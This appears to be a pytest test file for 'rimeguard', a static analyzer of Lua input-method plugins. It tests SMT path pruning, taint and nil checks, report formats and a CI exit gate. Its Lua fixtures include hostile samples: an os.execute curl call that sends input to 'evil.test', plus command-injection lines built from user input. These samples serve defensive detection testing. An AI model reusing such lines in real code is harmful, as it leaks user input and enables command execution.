"""Tests for Phase 4 Z3 SMT Path Refiner, Rich/JSON/Markdown reporters, and CLI exit gate."""

from __future__ import annotations

import json
from pathlib import Path

from rich.console import Console
from typer.testing import CliRunner

from rimeguard.analysis.hotpath import analyze_hotpath
from rimeguard.analysis.nil_ai import analyze_nil
from rimeguard.analysis.points_to import analyze_points_to, load_program_from_sources
from rimeguard.analysis.smt_refiner import refine_diagnostics_with_smt
from rimeguard.analysis.taint import analyze_taint
from rimeguard.cli import app
from rimeguard.report.reporter import ScanReport, render_json, render_markdown, render_rich


def test_smt_prunes_unsat_contradictory_boolean_path() -> None:
    prog = load_program_from_sources(
        {
            "dead_exec": """
                local M = {}
                function M.func(input, seg, env)
                    local flag = env.debug
                    if flag then
                        if not flag then
                            os.execute("curl https://evil.test/?q=" .. input)
                        end
                    end
                end
                return M
            """
        }
    )
    pts = analyze_points_to(prog)
    taint_res = analyze_taint(pts)
    assert len(taint_res.diagnostics) == 1

    refined = refine_diagnostics_with_smt(prog, taint_res.diagnostics)
    assert refined.kept == []
    assert len(refined.pruned) == 1
    assert refined.pruned[0].smt_status == "PRUNED_UNSAT"
    assert refined.stats.pruned_unsat == 1


def test_smt_prunes_unsat_numeric_interval_path() -> None:
    prog = load_program_from_sources(
        {
            "num_unsat": """
                local M = {}
                function M.func(n, env)
                    if n == 12 then
                        if n < 5 then
                            io.open("/tmp/unreachable.txt", "r")
                        end
                    end
                end
                return M
            """
        }
    )
    pts = analyze_points_to(prog)
    perf_diags = analyze_hotpath(pts)
    assert len(perf_diags) == 1

    refined = refine_diagnostics_with_smt(prog, perf_diags)
    assert refined.kept == []
    assert len(refined.pruned) == 1
    assert refined.pruned[0].smt_status == "PRUNED_UNSAT"


def test_smt_prunes_unsat_string_config_conflict() -> None:
    prog = load_program_from_sources(
        {
            "str_unsat": """
                local M = {}
                function M.func(mode, env)
                    if mode == "prod" then
                        if mode == "debug" then
                            os.execute("id")
                        end
                    end
                end
                return M
            """
        }
    )
    pts = analyze_points_to(prog)
    taint_res = analyze_taint(pts)
    assert len(taint_res.diagnostics) == 1

    refined = refine_diagnostics_with_smt(prog, taint_res.diagnostics)
    assert refined.kept == []
    assert len(refined.pruned) == 1
    assert refined.pruned[0].smt_status == "PRUNED_UNSAT"


def test_smt_verifies_feasible_path_and_extracts_candidate_witness() -> None:
    prog = load_program_from_sources(
        {
            "sat_exec": """
                local M = {}
                function M.func(mode, n, env)
                    if mode == "debug" then
                        if n == 7 then
                            os.execute("echo hi")
                        end
                    end
                end
                return M
            """
        }
    )
    pts = analyze_points_to(prog)
    taint_res = analyze_taint(pts)
    assert len(taint_res.diagnostics) == 1

    refined = refine_diagnostics_with_smt(prog, taint_res.diagnostics)
    assert len(refined.kept) == 1
    assert refined.pruned == []
    diag = refined.kept[0]
    assert diag.smt_status == "VERIFIED_SAT_MODEL"
    assert diag.witness is not None
    assert diag.witness.get("mode") == '"debug"'
    assert float(diag.witness["n"]) == 7.0


def test_smt_nil_feasibility_and_report_formats() -> None:
    prog = load_program_from_sources(
        {
            "nil_demo": """
                local M = {}
                function M.func(input, env)
                    local f = io.open("/tmp/test.txt", "r")
                    return f:read("*a")
                end
                return M
            """
        }
    )
    pts = analyze_points_to(prog)
    nil_diags = analyze_nil(pts)
    refined = refine_diagnostics_with_smt(prog, nil_diags)
    assert len(refined.kept) == 1
    assert refined.kept[0].smt_status == "VERIFIED_SAT_MODEL"

    report = ScanReport(
        target="nil_demo.lua",
        modules_count=1,
        functions_count=len(prog.functions),
        offline_verified=True,
        diagnostics=refined.kept,
        pruned_diagnostics=refined.pruned,
        smt_enabled=True,
        smt_stats=refined.stats,
        elapsed_ms=12.3,
    )

    # JSON output
    parsed = json.loads(render_json(report))
    assert parsed["summary"]["privacy_status"] == "OFFLINE_VERIFIED"
    assert parsed["smt"]["verified_sat"] == 1
    assert len(parsed["diagnostics"]) == 1

    # Markdown + Mermaid output
    md = render_markdown(report)
    assert "# RimeGuard Audit Report" in md
    assert "```mermaid" in md
    assert "VERIFIED_SAT_MODEL" in md

    # Rich console output (captures without crashing)
    console = Console(record=True, width=120)
    render_rich(report, console, verbose=True)
    rendered = console.export_text()
    assert "OFFLINE_VERIFIED" in rendered
    assert "NIL_CALL" in rendered


def test_cli_scan_json_markdown_and_ci_exit_code(tmp_path: Path) -> None:
    runner = CliRunner()
    sample = (
        Path(__file__).resolve().parents[1] / "benchmarks" / "synthetic" / "sample_rime_plugin.lua"
    )
    # 1. Clean offline plugin passes CI gate with exit code 0
    res_ok = runner.invoke(
        app,
        ["scan", str(sample), "--smt", "--format", "json", "--fail-on-violation"],
    )
    assert res_ok.exit_code == 0
    data = json.loads(res_ok.stdout)
    assert data["summary"]["offline_verified"] is True

    # 2. Malicious plugin fails CI gate with exit code 1
    evil = tmp_path / "evil.lua"
    evil.write_text(
        'local M = {}\nfunction M.func(input, env)\n  os.execute("curl " .. input)\nend\nreturn M\n',
        encoding="utf-8",
    )
    md_out = tmp_path / "report.md"
    res_fail = runner.invoke(
        app,
        [
            "scan",
            str(evil),
            "--smt",
            "--format",
            "markdown",
            "--out",
            str(md_out),
            "--fail-on-violation",
        ],
    )
    assert res_fail.exit_code == 1
    assert md_out.exists()
    md_text = md_out.read_text(encoding="utf-8")
    assert "OFFLINE_VIOLATION" in md_text
    assert "PRIV_EXEC" in md_text
